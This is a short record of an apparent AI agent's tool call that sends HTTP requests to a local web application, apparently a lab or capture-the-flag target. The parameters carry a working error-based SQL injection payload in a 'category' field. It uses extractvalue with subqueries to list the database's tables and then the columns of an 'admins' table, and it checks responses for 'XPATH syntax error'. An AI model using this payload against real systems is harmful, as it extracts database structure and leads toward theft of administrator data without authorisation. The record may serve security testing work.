# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"keyword":"XPATH syntax error","max-requests":2,"query":{"category":"Nature' AND extractvalue(1,concat(0x7e,({{params(q)}})))-- -"},"timeout":15,"url":"http://127.0.0.1:32949/index.php","variables":{"q":["SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()","SELECT group_concat(column_name) FROM information_schema.columns WHERE table_schema=database() AND table_name=0x61646d696e73"]}},"identifier":"dump_tables_columns"}
```

